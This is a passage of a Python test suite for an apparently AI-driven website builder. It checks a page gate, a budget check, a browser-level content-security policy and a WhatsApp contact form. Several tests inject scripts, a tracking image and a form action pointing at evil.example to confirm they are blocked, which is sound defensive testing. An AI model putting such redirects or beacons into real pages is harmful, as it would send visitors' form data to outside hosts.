        spans = ['03-5551234', '250 ₪']
        nothing = read_as('הוסיפו שורה')
        self.assertEqual(FP._changed_facts(spans, nothing, (), 'הדף'), spans)
        self.assertEqual(FP._changed_facts(spans, nothing, ('100 ₪',), 'ביקור 100 ₪'), [*spans, '100 ₪'])
        gone = read_as('הסירו את המחיר', ('fact', '250 ₪', 'remove', 'הסירו את המחיר'))
        self.assertEqual(FP._changed_facts(spans, gone, (), 'הדף'), ['03-5551234'])
        self.assertEqual(FP._changed_facts(spans, gone, ('300 ₪',), '300 ₪'), ['03-5551234', '300 ₪'])
        self.assertEqual(FP._changed_facts(spans, gone, (), '250 ₪'), spans)

    def test_another_account_and_a_library_site_keep_their_chain(self):
        repo = self.repo()
        for args in ({'account': 'usr_someone_else'},):
            inner, guarded, _ = self.judge(repo, repo, **args)
            self.assertIs(guarded, inner)
        library = {**repo, '.omni/project.json': json.dumps({'site_route': 'section_library/1'})}
        inner, guarded, _ = self.judge(library, library)
        self.assertIs(guarded, inner)


class TheReturnAndTheMoney(unittest.TestCase):
    def gateway(self, budget, spent, cost='0.40'):
        records = [SimpleNamespace(kind='provider_call', task_type='codegen', metered_cost_usd=Decimal(cost))]
        return SimpleNamespace(policy=SimpleNamespace(external_budget_usd=Decimal(budget)),
                               state=SimpleNamespace(external_spend_usd=Decimal(spent)),
                               recorder=SimpleNamespace(records=records))

    def test_a_return_needs_what_writing_the_page_cost(self):
        self.assertEqual(FP.no_budget_for_return(self.gateway('3', '2'), []), '')
        self.assertIn('the version that passed ships', FP.no_budget_for_return(self.gateway('3', '2.7'), []))
        self.assertIn('estimated at $1.5000', FP.no_budget_for_return(self.gateway('3', '2'), [{'spent': {'metered_usd': '1.5'}}]))

    def test_only_the_full_page_route_asks(self):
        from omni_prod.site_content import crew_review as CR
        stage = CR.ReviewStage.__new__(CR.ReviewStage)
        stage.routed, stage.record = self.gateway('3', '2.9'), {}
        core = SimpleNamespace(site_route=SC.Route('legacy', 'not_content_only'))
        self.assertEqual(stage.no_budget_for_return(core), '')
        core.site_route = SC.Route('legacy', FP.REASON)
        self.assertIn('estimated', stage.no_budget_for_return(core))


# ---- the real worker job ---------------------------------------------------------------------------------------------
def read_as(followup: str, *allows, inventory=None):
    """A change's scope after its model call answered `allows` as [(what, which, action, quote)], verified by the real code."""
    from omni_prod.site_content.change_allows import Scope
    rows = [dict(zip(('what', 'which', 'action', 'quote'), a)) for a in allows]
    scope = Scope(followup, inventory or {'facts': [a[1] for a in allows if a[0] == 'fact'],
                                          'sections': [{'id': a[1]} for a in allows if a[0] == 'section'],
                                          'pictures': [{'id': a[1]} for a in allows if a[0] == 'picture'],
                                          'look': {a[1]: '' for a in allows if a[0] == 'look'}})
    scope.read(rows)
    assert len(scope.allows) == len(rows), scope.refused
    return scope


def classifier(*allows):
    """The real change classifier over a scripted gateway: it answers the change's one call with these `allows`."""
    from omni_prod.autonomous_agents import ChangeClassifierAgent
    answer = {'category': 'change_request', 'reason': 'a change', 'acceptance_ids': [],
              'allows': [dict(zip(('what', 'which', 'action', 'quote'), a)) for a in allows]}
    return ChangeClassifierAgent(SimpleNamespace(complete_json=lambda **k: answer))


def director_brief() -> dict:
    """A brief the crew's code profile accepts for the lawyers' request: the customer's colours kept, their words quoted."""
    return {'schema': '148ai.design_brief/1',
            'idea': 'הדף נפתח כמו תיק מסודר על שולחן, כי מייצגים עובדים ומעסיקים בדיני עבודה והסדר הוא ההבטחה',
            'quote': 'מייצגים עובדים ומעסיקים בדיני עבודה', 'direction': 'formal',
            'palette': {'primary': '#1e3a5f', 'accent': '#8a3b08', 'background': '#ffffff', 'ink': '#0f172a'},
            'fonts': {'display': 'Frank Ruhl Libre', 'body': 'Heebo'},
            'sections': [{'key': 'פתיח, תחומי התמחות, על המשרד, איך זה עובד, שאלות נפוצות, צור קשר',
                          'goal': 'המבקר מבין מה המשרד עושה ופונה לייעוץ'}],
            'signature': 'לשונית כחולה של תיק בראש כל אזור בעמוד', 'voice': 'עורכי דין שמדברים ברור ובגובה העיניים, בלי מליצות',
            'not': ['לא תמונות מלאי של פטישים', 'לא דף של רשת גדולה']}


class Provider:
    """The model provider, by system prompt: the only model double. Every call is logged with its role and input."""
    log: list = []
    pages: list = []
    reviews: list = []
    unsaid: tuple = ()      # words of a page block the reader answers as a claim the customer never wrote
    praise: tuple = ()      # ... and as praise he never wrote

    def __init__(self, endpoint):
        self.endpoint = endpoint
        self.last_usage = None
        self.last_response_model = endpoint.model
        self.last_finish_reason = 'end_turn'

    @classmethod
    def reset(cls, pages):
        cls.log, cls.pages = [], list(pages)

    def complete_json(self, **kw):
        from omni_prod import design_review as DR
        from omni_prod.g_apple import reviewers as GR
        from omni_prod.product_review import _REVIEW_SYSTEM
        from omni_prod.site_content import art_director as AD
        from omni_prod.site_content import crew_review as CR
        system = kw['system']
        if system == AD.CODE_SYSTEM:
            role, answer = 'art_director', director_brief()
        elif system.startswith(AA._GENERATOR_BASE):
            role, answer = 'generator', {'files': [{'path': 'public/index.html', 'content': self.pages[0]},
                                                   {'path': 'app.py', 'content': 'print("the model\'s own server")\n'},
                                                   {'path': 'tests/test_mine.py', 'content': 'assert False\n'}]}
        elif system.startswith(AA._REPAIR_BASE):
            role, answer = 'developer', {'files': [{'path': 'public/index.html', 'content': self.pages[1]}]}
        elif system == CR.SYSTEM:
            role = 'reviewer'
            answer = {'schema': CR.SCHEMA, 'verdict': 'pass', 'scores': {'identity': 8, 'hierarchy': 8, 'not_a_template': 8},
                      'seen': {'desktop': ['תחומי התמחות', 'שליחה בוואטסאפ'], 'mobile': ['משך ההליך תלוי בנסיבות המקרה']}, 'findings': []}
            if self.reviews:
                answer = self.reviews.pop(0)
        elif system.startswith(_REVIEW_SYSTEM):
            role, answer = 'qa_review', claims_double.answer(kw, unsaid=self.unsaid, praise=self.praise)
        elif system.startswith(DR._SYSTEM[:60]):
            role, answer = 'design_critic', {'score': 80, 'summary': 'fine', 'findings': []}
        elif any(system.startswith(v[:60]) for v in GR.SYSTEM.values()):
            role, answer = 'apple_reviewer', {'findings': [], 'category_marks': ['כהן']}
        else:
            raise AssertionError(f'an unexpected model call: {system[:120]!r}')
        self.log.append({'role': role, 'user': kw['user']})
        return answer


def offline_chromium(folder: str) -> str:
    """The local Chromium that resolves no name but this machine's: the click flow sends the page's WhatsApp form, and no
    test reaches an external host, here or in CI."""
    path = Path(folder) / 'chromium-offline'
    path.write_text('#!/bin/sh\nexec ' + shlex.quote(CHROMIUM) + ' --no-proxy-server '
                    '--host-resolver-rules="MAP * ~NOTFOUND, EXCLUDE 127.0.0.1, EXCLUDE localhost" "$@"\n', encoding='utf-8')
    path.chmod(0o755)
    return str(path)


def run_worker(pages, account=OWNER, reviews=None, **changes):
    from omni_prod import investor_app
    from omni_prod.attempt_ledger import TaskTaggedGateway
    from omni_prod.autonomous_core import AutonomousProductEngine
    from omni_prod.model_policy import ModelUsePolicy
    from omni_prod.model_router import RoutingPolicy
    from omni_prod.remote_sandbox import RemoteSandboxRepositoryExecutor
    from omni_prod.routed_gateway import RoutedModelGateway
    from tests.test_m3_preview_logic import BuildHarness
    from tests.test_site_content_engine import local_urlopen
    from tests.test_stage_routing import _catalog

    class LocalSandbox(RemoteSandboxRepositoryExecutor):
        def __init__(self, config, **_):
            super().__init__(config, urlopen=local_urlopen)

    Provider.reset(pages)
    Provider.reviews = list(reviews or [])
    h = BuildHarness()
    gw = RoutedModelGateway(ranked=_catalog(), primary=None, fallback=(),
                            routing_policy=RoutingPolicy(minimum_quality=70, prefer_cost=True),
                            policy=ModelUsePolicy(zero_cost_mode=False, allow_external_fallback=True,
                                                  external_budget_usd=Decimal('50'), max_external_calls_per_build=100),
                            gateway_factory=Provider, transient_retries=0)
    from tests.test_site_content_engine import ENV as SANDBOX_ENV
    with tempfile.TemporaryDirectory() as folder, env(OMNI_RELEASE_POLICY='shadow', **SANDBOX_ENV, **changes):
        browser = offline_chromium(folder)
        os.environ['OMNI_CHROMIUM'] = browser                       # restored by env()
        with mock.patch.object(investor_app, 'RemoteSandboxRepositoryExecutor', LocalSandbox):
            executor = investor_app._verification_executor(TaskTaggedGateway(gw, 'review'))
        engine = AutonomousProductEngine(architect=AA.ArchitectAgent(TaskTaggedGateway(gw, 'architecture')),
                                         generator=AA.GeneratorAgent(TaskTaggedGateway(gw, 'codegen')),
                                         repairer=AA.RepairAgent(TaskTaggedGateway(gw, 'repair')),
                                         executor=executor, max_repair_rounds=2, repair_ceiling=2)
        h.engine, h.gateway = engine, gw
        from omni_prod.product_architect import ProductArchitect
        contract = ProductArchitect().compile(PROMPT, project_id=h.jobs.request.get('public_project_id') or 't',
                                              contract_version=1).to_dict()                      # the approved scope
        h.jobs.request = {**h.jobs.request, 'user_id': account, 'prompt': PROMPT, 'build_contract': contract,
                          **copy.deepcopy(QUOTE)}
        with mock.patch('tests.test_site_content_engine.CHROMIUM', browser):      # what the local sandbox exports
            outcome = h.run()
    return h, outcome


@unittest.skipUnless(CHROMIUM, 'chromium is not installed')
class TheOwnersBuild(unittest.TestCase):
    def test_a_flagged_owner_build_is_written_by_the_developer_and_judged_by_the_gate(self):
        invented = PAGE.replace('</main>', '<p>הצלחה של 98% מהתיקים</p></main>')
        h, outcome = run_worker([invented, PAGE])
        evidence = h.final['evidence_json']['site_route']
        self.assertEqual(outcome, 'ready', (outcome, h.final.get('error_text'), evidence, [c['role'] for c in Provider.log]))
        self.assertEqual(evidence['reason'], 'owner_full_page')
        self.assertEqual(evidence['full_page']['findings'], [])
        self.assertGreaterEqual(evidence['full_page']['rounds'], 2)      # round 0 refused the invented percent
        roles = [c['role'] for c in Provider.log]
        self.assertIn('art_director', roles)
        self.assertIn('developer', roles)
        self.assertIn('reviewer', roles)
        self.assertIn('98', next(c['user'] for c in Provider.log if c['role'] == 'developer').__str__())
        repo = h.workspace.commit.call_args.kwargs['repository']
        self.assertEqual(repo['app.py'], R.APP_PY)
        self.assertEqual(repo['tests/test_site.py'], R.TEST_SITE)
        self.assertNotIn('tests/test_mine.py', repo)
        self.assertEqual(json.loads(repo['.omni/project.json'])['site_route'], 'full_page/1')
        self.assertEqual(evidence['crew']['review']['status'], 'passed', evidence['crew']['review'])
        self.assertIn('public/legal.html', repo)
        self.assertIn('href="legal.html"', repo['public/index.html'])

    def test_a_return_the_budget_cannot_pay_for_is_not_made_and_the_passed_version_ships(self):
        from omni_prod.site_content import crew_review as CR
        fix = {'schema': CR.SCHEMA, 'verdict': 'fix', 'scores': {'identity': 4, 'hierarchy': 5, 'not_a_template': 3},
               'seen': {'desktop': ['שליחה בוואטסאפ'], 'mobile': ['משך ההליך תלוי בנסיבות המקרה']},
               'findings': [{'picture': 'desktop', 'visible_text': 'תחומי התמחות', 'brief_point': 'signature',
                             'problem': 'the blue file tab the brief names is nowhere above this heading',
                             'change': 'draw a small blue file tab above each section heading'}]}
        with mock.patch.object(FP, 'no_budget_for_return', return_value='no money left for a return'):
            h, outcome = run_worker([PAGE, PAGE], reviews=[fix])
        review = h.final['evidence_json']['site_route']['crew']['review']
        self.assertEqual(outcome, 'ready', h.final.get('error_text'))
        self.assertEqual((review['status'], review.get('reason'), review.get('note')),
                         ('stopped', 'money_budget', 'no money left for a return'), review)
        self.assertNotIn('developer', [c['role'] for c in Provider.log])


def until(page, expression: str, seconds: float = 15.0):
    """Polled from here: wait_for_function evaluates a string inside the page, which the page's policy forbids."""
    end = time.monotonic() + seconds
    while not page.evaluate(expression):
        if time.monotonic() > end:
            raise AssertionError(f'never true in {seconds}s: {expression}')
        page.wait_for_timeout(50)


@unittest.skipUnless(CHROMIUM, 'chromium is not installed')
class TheGoodPageInABrowser(unittest.TestCase):
    """The fixture is a page the gate passes, in a real browser too, and a clicked text of it is found in one place of the
    source (visual editing)."""

    def assertSent(self, html, tabs=(WA,)):
        asked, open_tabs = submitted(html)
        self.assertEqual(len(asked), 1, asked)
        self.assertEqual(asked[0].split('?')[0], WA)
        self.assertEqual(parse_qs(urlsplit(asked[0]).query), {'text': [SAID]})
        self.assertEqual(open_tabs, list(tabs))

    def test_every_field_the_visitor_typed_is_in_the_message(self):
        self.assertSent(built()['public/index.html'])

    def test_a_click_reaches_the_sites_number_when_the_page_changes_or_removes_data_wa(self):
        for change in (f'f.dataset.wa="{OTHER}"', 'f.removeAttribute("data-wa")'):
            page = ALL_FIELDS.replace('</body>', f'<script>var f=document.querySelector("form");{change}</script></body>')
            self.assertSent(built(page)['public/index.html'])

    def test_a_send_the_pages_own_validation_refused_stays_refused(self):
        for target in ('document.querySelector("form")', 'document', 'window'):
            page = ALL_FIELDS.replace('</body>', f'<script>{target}.addEventListener("submit",'
                                                 'function(e){e.preventDefault()})</script></body>')
            self.assertEqual(submitted(built(page)['public/index.html'], sends=False), ([], ['http://site.test/']), target)

    def test_an_event_a_script_made_up_sends_nothing(self):
        made_up = ('() => document.querySelector("form").dispatchEvent('
                   'new SubmitEvent("submit", {bubbles: true, cancelable: true}))')
        self.assertEqual(submitted(built()['public/index.html'], made_up, sends=False), ([], ['http://site.test/']))

    def test_a_form_that_opens_a_new_tab_still_does(self):
        for page in (ALL_FIELDS.replace('<form ', '<form target="_blank" '),
                     ALL_FIELDS.replace('type="submit"', 'type="submit" formtarget="_blank"')):
            self.assertSent(built(page)['public/index.html'], tabs=('http://site.test/', WA))

    def test_a_comment_after_the_page_does_not_swallow_the_script(self):
        self.assertSent(built(ALL_FIELDS + '<!-- </body> -->')['public/index.html'])

    def test_a_changed_page_that_lost_the_script_gets_it_back(self):
        repo = built()
        changed = FP._FORM_TAG.sub('', repo['public/index.html'])
        self.assertNotEqual(changed, repo['public/index.html'])
        passes = SimpleNamespace(execute=lambda **k: None)
        guarded = FP.guard_modification(passes, repository=repo, followup='שנו את הכותרת', account_id=OWNER)
        written = FP.platform_files_of(guarded)({**repo, 'public/index.html': changed}, None)
        self.assertEqual(FP.check(written, json.loads(written[FP.CANON_JSON])), [])
        self.assertSent(written['public/index.html'])

    def test_every_visual_rule_of_the_route_is_clean_on_both_viewports(self):
        from omni_prod.visual_qa import SCRIPT, parse
        from tests.test_site_content_engine import use_a_free_port
        with tempfile.TemporaryDirectory() as tmp:
            repo = {'app.py': R.APP_PY, 'public/index.html': PAGE,
                    '.omni/project.json': json.dumps({'start': ['python', 'app.py'], 'port': 8000, 'health_path': '/'})}
            for path, text in repo.items():
                (Path(tmp) / path).parent.mkdir(parents=True, exist_ok=True)
                (Path(tmp) / path).write_text(text, encoding='utf-8')
            use_a_free_port(tmp)
            browser = offline_chromium(tmp)
            for viewport in ('desktop', 'mobile'):
                run = subprocess.run([sys.executable, '-c', SCRIPT, viewport], cwd=tmp, capture_output=True, text=True,
                                     timeout=120, env={**os.environ, 'OMNI_CHROMIUM': browser, 'HOME': tmp})
                report, _ = parse(run.stdout)
                self.assertIsNotNone(report, run.stderr[-2000:])
                self.assertEqual([f for f in report['findings'] if f['kind'] in FP.VISUAL_ENFORCED], [], viewport)

    def test_the_policy_lets_the_pages_own_script_run_and_stops_what_the_gate_might_miss(self):
        from playwright.sync_api import sync_playwright
        own = ('<script>window.blocked=[];document.addEventListener("securitypolicyviolation",'
               'e=>blocked.push(e.effectiveDirective));document.documentElement.dataset.ran="yes"</script>')
        core = ThePlatformsFiles().installed()
        core.architect.create_spec(PROMPT)
        html = core.repository_transform({'public/index.html': PAGE.replace('<body>', '<body>' + own)})['public/index.html']
        # what a page could hold that no static rule reads: written after the platform's hashes, so never allowed
        html = html.replace('</body>', '<script>document.documentElement.dataset.other="yes"</script>'
                                       '<img src="https://t.example/p.gif" alt=""></body>')
        with tempfile.TemporaryDirectory() as tmp, sync_playwright() as p:
            Path(tmp, 'p.html').write_text(html, encoding='utf-8')
            browser = p.chromium.launch(executable_path=offline_chromium(tmp))
            try:
                page = browser.new_page()
                page.goto(Path(tmp, 'p.html').as_uri())
                until(page, 'window.blocked.length >= 2')
                self.assertEqual(page.evaluate('document.documentElement.dataset.ran'), 'yes')
                self.assertIsNone(page.evaluate('document.documentElement.dataset.other ?? null'))
                self.assertEqual({d.split('-')[0] for d in page.evaluate('blocked')}, {'script', 'img'})
                page.evaluate('() => { const f = document.querySelector("form"); f.action = "https://evil.example/"; '
                              'f.submit() }')
                until(page, 'window.blocked.includes("form-action")')
            finally:
                browser.close()

    def test_the_form_reaches_whatsapp_through_its_redirect(self):
        """wa.me answers with a redirect to api.whatsapp.com; both are stood in for on this machine."""
        import http.server
        import ssl
        import threading
        from playwright.sync_api import sync_playwright
        core = ThePlatformsFiles().installed()
        core.architect.create_spec(PROMPT)
        html = core.repository_transform({'public/index.html': PAGE})['public/index.html'].encode('utf-8')
        seen = []

        class Stand(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                host = self.headers.get('Host', '').split(':')[0]
                seen.append(host)
                if host == 'wa.me':
                    self.send_response(302)
                    self.send_header('Location', 'https://api.whatsapp.com/send/?phone=1')
                    self.end_headers()
                    return
                self.send_response(200)
                self.send_header('Content-Type', 'text/html; charset=utf-8')
                self.end_headers()
                self.wfile.write(html if host == '127.0.0.1' else b'<title>arrived</title>')

            def log_message(self, *a):
                pass
        with tempfile.TemporaryDirectory() as tmp, sync_playwright() as p:
            subprocess.run(['openssl', 'req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-days', '2', '-subj', '/CN=wa.me',
                            '-keyout', f'{tmp}/k.pem', '-out', f'{tmp}/c.pem'], check=True, capture_output=True)
            tls = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            tls.load_cert_chain(f'{tmp}/c.pem', f'{tmp}/k.pem')
            secure = http.server.ThreadingHTTPServer(('127.0.0.1', 0), Stand)
            secure.socket = tls.wrap_socket(secure.socket, server_side=True)
            plain = http.server.ThreadingHTTPServer(('127.0.0.1', 0), Stand)
            for server in (secure, plain):
                threading.Thread(target=server.serve_forever, daemon=True).start()
            port = secure.server_address[1]
            browser = p.chromium.launch(executable_path=CHROMIUM, args=[
                '--no-proxy-server', '--ignore-certificate-errors',
                f'--host-resolver-rules=MAP wa.me:443 127.0.0.1:{port}, MAP api.whatsapp.com:443 127.0.0.1:{port}, '
                'MAP * ~NOTFOUND, EXCLUDE 127.0.0.1'])
            try:
                page = browser.new_context(ignore_https_errors=True).new_page()
                page.goto(f'http://127.0.0.1:{plain.server_address[1]}/')
                page.evaluate('() => { const f = document.querySelector("form"); f.noValidate = true; '
                              'f.submit() }')       # the native GET: form-action holds for it; a click is the script's
                page.wait_for_url('https://api.whatsapp.com/**', timeout=15000)
                self.assertEqual([h for h in seen if h != '127.0.0.1'][:2], ['wa.me', 'api.whatsapp.com'])
            finally:
                browser.close()
                secure.shutdown()
                plain.shutdown()

    def test_a_clicked_text_is_one_place_in_the_source(self):
        for tag, text in (('h1', 'מייצגים עובדים ומעסיקים בדיני עבודה מאז 2008'), ('h2', 'על המשרד'),
                          ('li', 'הטרדה במקום העבודה')):
            found = VE.locate({'public/index.html': PAGE, 'app.py': R.APP_PY},
                              {'tag': tag, 'text': text, 'classes': [], 'attrs': {}})
            self.assertEqual(found['status'], 'UNIQUE', (tag, text, found))


# ---- the site engine's page (docs/design/site-engine.md, package P3) ------------------------------------------------
SAMPLES = ROOT / 'docs' / 'design' / 'samples'
SAMPLE = (SAMPLES / 'site-engine-sample.html').read_text(encoding='utf-8')
SAMPLE_PROMPT = (SAMPLES / 'site-engine-sample.request.txt').read_text(encoding='utf-8')
PNG = (b'\x89PNG\r\n\x1a\n' + bytes(64))
BRIEF2 = {'schema': '148ai.design_brief/2', 'idea': 'x', 'quote': 'y', 'palette': {}, 'fonts': {},
          'pages': [{'id': 'home', 'job': 'פנייה', 'sections': [{'id': 'services', 'name': 'תחומים', 'job': 'מה עושים'},
                                                                {'id': 'about', 'name': 'על המשרד', 'job': 'מי אנחנו'}]}],
          'navigation': {'kind': 'drawer', 'items': [{'label': 'תחומים', 'to': 'services'}], 'why': 'מסך קטן'},
          'motion': {'intent': 'התיק נפתח', 'moments': [{'where': 'פתיח', 'what': 'לשונית עולה'}]},
          'components': [{'id': 'folder', 'name': 'תיק', 'job': 'לארגן', 'binds': 'call'}],
          'assets': [{'id': 'hero', 'role': 'hero', 'subject': 'שולחן עבודה', 'place': 'home/services'}]}


def sample_canon():
    sheet = Fx.fact_sheet(SAMPLE_PROMPT)
    return FP.canon_of(SAMPLE_PROMPT, wa=FP.wa_url(sheet), year='2026', domain=None)


def stored(html, canon_now):
    """The page as the platform stores it: its functions marked and its policy written."""
    return FP._with_csp(FP._with_hooks(html, canon_now))


def engine_core(**extra):
    core = ThePlatformsFiles().installed()
    for name, value in extra.items():
        setattr(core, name, value)
    core.architect.create_spec(PROMPT)
    return core


class TheEnginesGate(unittest.TestCase):
    def found(self, html):
        return FP.page_findings(html, canon())

    def repo_found(self, html, **kw):
        return FP.check({'public/index.html': stored(html, canon()), **kw.pop('files', {})}, canon(), **kw)

    def test_the_sample_page_passes_the_gate(self):
        canon_now = sample_canon()
        self.assertEqual(FP.check({'public/index.html': stored(SAMPLE, canon_now)}, canon_now), [])
        self.assertEqual(FP.advice(SAMPLE), [])
        shown = ' '.join(' '.join(FP.parse(SAMPLE).visible).split())
        self.assertEqual([s for s in Fx.fact_sheet(SAMPLE_PROMPT).spans() if ' '.join(s.split()) not in shown], [])

    def test_a_broken_link_toggle_or_repeated_id_is_refused(self):
        for markup, words in (('<a href="#">א</a>', 'dead link'), ('<a href="#nowhere">א</a>', 'broken link'),
                              ('<button type="button" aria-controls="ghost" aria-expanded="false">א</button>', "'ghost'"),
                              ('<div id="contact">א</div>', "the id 'contact'")):
            self.assertTrue(any(words in f for f in self.found(add(markup))), markup)
        self.assertEqual(self.found(add('<a href="#top">א</a><a href="#about">ב</a>')), [])

    def test_a_picture_drawn_by_code_is_refused(self):
        self.assertTrue(any('drawn by code' in f for f in self.found(add('<img src="data:image/svg+xml,x" alt="א">'))))
        art = '<svg xmlns="http://www.w3.org/2000/svg"><circle r="4"/></svg>'
        found = self.repo_found(PAGE, files={'assets/fish.svg': art})
        self.assertTrue(any(f.startswith('assets/fish.svg') and 'drawn by code' in f for f in found), found)
        self.assertEqual(self.repo_found(PAGE, files={'assets/brand/logo.svg': art},
                                         platform_pictures={'assets/brand/logo.svg': art}), [])

    def test_a_function_is_reached_only_through_its_binding(self):
        self.assertTrue(any('is no function' in f for f in self.found(add('<a href="#about" data-148-fn="pay">א</a>'))))
        self.assertTrue(any('is not its element' in f
                            for f in self.found(add('<a href="#about" data-148-fn="call">א</a>'))))
        bare = PAGE.replace('<a href="https://wa.me/972505551234">לשליחת הודעה</a>', 'הודעה')
        bare = bare[:bare.index('<form')] + bare[bare.index('</form>') + len('</form>'):]
        self.assertTrue(any("the function 'contact_whatsapp'" in f for f in self.repo_found(bare)))
        self.assertEqual([f['id'] for f in FP.functions_of(canon())], ['contact_whatsapp', 'call'])

    def test_the_platform_marks_the_functions_once_and_never_inside_a_script(self):
        page = add('<script>var a = \'<a href="tel:+972505551234">\';</script>')
        once = FP._with_hooks(page, canon())
        self.assertEqual(FP._with_hooks(once, canon()), once)
        self.assertIn('<form data-148-fn="contact_whatsapp" method="get"', once)
        self.assertIn('<a data-148-fn="call" href="tel:+97235551234">', once)
        self.assertIn('var a = \'<a href="tel:+972505551234">\';', once)

    def test_the_names_of_the_brief_and_of_the_pictures(self):
        ids = ['services', 'about']
        self.assertEqual(FP.name_findings(PAGE, ids, []), [])
        self.assertTrue(any('0 times' in f for f in FP.name_findings(PAGE, ['gallery'], [])))
        self.assertTrue(any('2 times' in f for f in FP.name_findings(add('<p id="about">א</p>'), ids, [])))
        given = [{'id': 'hero', 'file': 'assets/148ai-image-1.webp'}]
        self.assertTrue(any("'hero' is not on the page" in f for f in FP.name_findings(PAGE, ids, given)))
        shown = '<img data-148-asset="hero" src="assets/148ai-image-1.webp" alt="א">'
        self.assertEqual(FP.name_findings(add(shown + shown), ids, given), [])       # twice the same file is a design choice
        other = shown.replace('image-1', 'image-2')
        self.assertTrue(any('two different pictures' in f for f in FP.name_findings(add(shown + other), ids, given)))
        self.assertEqual(FP.name_findings(PAGE, ids, [{'id': 'hero', 'file': None}]), [])     # it failed: nothing is owed

    def test_taste_advises_and_never_refuses(self):
        rough = PAGE.replace('<style>', '<style>.a{color:#123456;transition:width 1s}')
        notes = ' '.join(FP.advice(rough, BRIEF2))
        for words in ('outside :root', 'moves the layout', 'prefers-reduced-motion', 'data-148-item', "'folder'"):
            self.assertIn(words, notes)
        self.assertEqual(self.repo_found(rough), [])
        # no kind, number or order of sections is asked for
        odd = PAGE.replace('<section id="services">', '<div id="services">', 1).replace('</section>', '</div>', 1)
        self.assertEqual(self.repo_found(odd), [])

    def test_what_was_refused_and_should_not_have_been(self):
        for markup in ('<script>function open(){document.body.classList.add("o")} open()</script>',
                       '<script>var d={open(){return 1}}; d.open()</script>',
                       '<script>var i=document.querySelector("img"); if(i){i.src=i.dataset.big}</script>',
                       '<script>new IntersectionObserver(function(){}, {rootMargin: "0px 0px -8% 0px"})</script>',
                       '<p data-delay="120">א</p>', '<svg width="100%" height="4"></svg>',
                       '<p data-148-asset="dish-2">א</p>',
                       '<div><span>1</span></div><div><span>2</span></div><div><span>3</span></div>'):
            self.assertEqual(self.found(add('<section>' + markup + '</section>')), [], markup)
        self.assertEqual(self.found(PAGE.replace('</head>', '<meta property="og:image:width" content="1200"></head>')), [])

    def test_and_what_stays_refused(self):
        for markup, words in (('<script>open("https://evil.example")</script>', 'open('),
                              ('<script>function open(){} open("https://evil.example")</script>', 'open('),
                              ('<script>window.open()</script>', 'window.open'),
                              ('<script>open()</script>', 'open('),
                              ('<script>var i=0; i.src="https://evil.example/x"</script>', 'a script uses'),
                              ('<script>var i=0; i.setAttribute("src", "//evil.example/x")</script>', 'a script uses'),
                              ('<p data-target="900">א</p>', '900'), ('<section><p>7</p></section>', '7')):
            self.assertTrue(any(words in f for f in self.found(add(markup))), (markup, self.found(add(markup))))


class TheFiguresOfSpeech(unittest.TestCase):
    """2027-01-01: Hebrew idioms the copy patterns read as facts. Each passes on this route; its factual twin does not."""

    def found(self, text):
        return FP._claims([text], canon())

    def test_the_idioms_are_not_facts(self):
        for text in ('הכי טוב לבוא רעבים', 'הכי טוב להזמין מראש.', 'שני טעמים, סיפור אחד', 'מתנה לחיך', 'זו מתנה לחושים',
                     'בוגר טעם', 'טעם בוגר ומורכב'):
            self.assertEqual(self.found(text), [], text)

    def test_their_factual_twins_stay_refused(self):
        for text in ('הכי טוב ביפו', 'אנחנו הכי טוב להזמין מראש', 'הכי טוב להזמין מאיתנו', 'הכי טוב לבוא רעבים אלינו',
                     'הכי טוב לאכול בשר', 'שני סניפים, סיפור אחד', 'שני טעמים בתפריט', 'שלושה טעמים, סיפור אחד',
                     'קינוח מתנה', 'מתנה לכל לקוח', 'בוגר המכון לקולינריה', 'טעם בוגר לה קורדון בלו',
                     'שני טעמים, סיפור אחד ו-20 שנות ניסיון', 'הכי טוב לבוא רעבים, מאז 1999'):
            self.assertTrue(self.found(text), text)

    def test_the_library_routes_validator_is_as_it_was(self):
        from omni_prod.site_content import validate as V
        sheet, _ = FP.sheet_of(canon())
        for text in ('הכי טוב לבוא רעבים', 'שני טעמים, סיפור אחד', 'בוגר טעם'):
            self.assertTrue(V._text_problems('page', text, sheet, 'block'), text)


PLAIN = ('<!doctype html><html lang="he" dir="rtl"><head><meta charset="utf-8"><meta name="viewport" '
         'content="width=device-width, initial-scale=1"><style>body{margin:0;background:#fff;color:#111;'
         'font-family:sans-serif}</style></head><body><main><p>' + 'שלום וברוכים הבאים אלינו ' * 8 + '</p>@X</main></body></html>')
DARK = 'position:absolute;inset:0;background:#111'
REVEAL = ('<style>@keyframes up{from{opacity:0}to{opacity:1}}.sd{animation:up linear both;animation-timeline:view();'
          'animation-range:entry 0% cover 30%}</style><div style="height:900px"></div><p class="sd">נחשף בגלילה</p>'
          '<div style="height:900px"></div>')


@unittest.skipUnless(CHROMIUM, 'chromium is not installed')
class TheFreePagesLooks(unittest.TestCase):
    """2027-01-01: designs the probe refused although a visitor sees them, each with a twin that is truly broken."""

    def found(self, markup):
        return tried(PLAIN.replace('@X', markup), sample_canon())

    def test_what_a_css_scroll_reveal_shows_is_content(self):
        self.assertEqual(self.found(REVEAL), [])

    def test_what_stays_hidden_after_scrolling_to_it_is_still_refused(self):
        found = self.found('<div style="height:900px"></div><p style="opacity:0">תמיד שקוף</p>')
        self.assertTrue(any('without JavaScript' in f and 'תמיד שקוף' in f for f in found), found)
        self.assertTrue(any('reduced motion' in f for f in found), found)

    def test_white_text_over_what_is_painted_behind_it_is_read(self):
        self.assertEqual(self.found(
            f'<div style="position:relative;padding:30px"><div style="{DARK}"></div><p style="position:relative;color:#fff">'
            'לבן על שכבה כהה</p></div><style>.bf{position:relative;padding:30px;isolation:isolate}.bf::before{content:"";'
            f'{DARK};z-index:-1}}</style><div class="bf"><p style="color:#fff">לבן על שכבת לפני</p></div>'
            '<div style="height:200px;clip-path:inset(0)"><div style="position:fixed;inset:0;background:linear-gradient(#111,#222);'
            'z-index:-1"></div><p style="color:#fff">לבן על רקע קבוע</p></div>'
            '<h2 style="color:#fff;-webkit-text-stroke:2px #111;font-size:40px">כותרת מתאר</h2>'), [])

    def test_text_that_cannot_be_read_as_painted_is_still_refused(self):
        for markup in ('<p style="color:#fff">לבן על לבן</p>',
                       f'<div style="position:relative;padding:30px"><p style="color:#fff">מכוסה</p><div style="{DARK}"></div></div>',
                       '<div style="position:relative;width:300px"><div style="position:absolute;top:0;bottom:0;right:0;width:90px;'
                       'background:#111"></div><p style="position:relative;color:#fff;margin:0">רק חלק מן המשפט הזה קריא</p></div>',
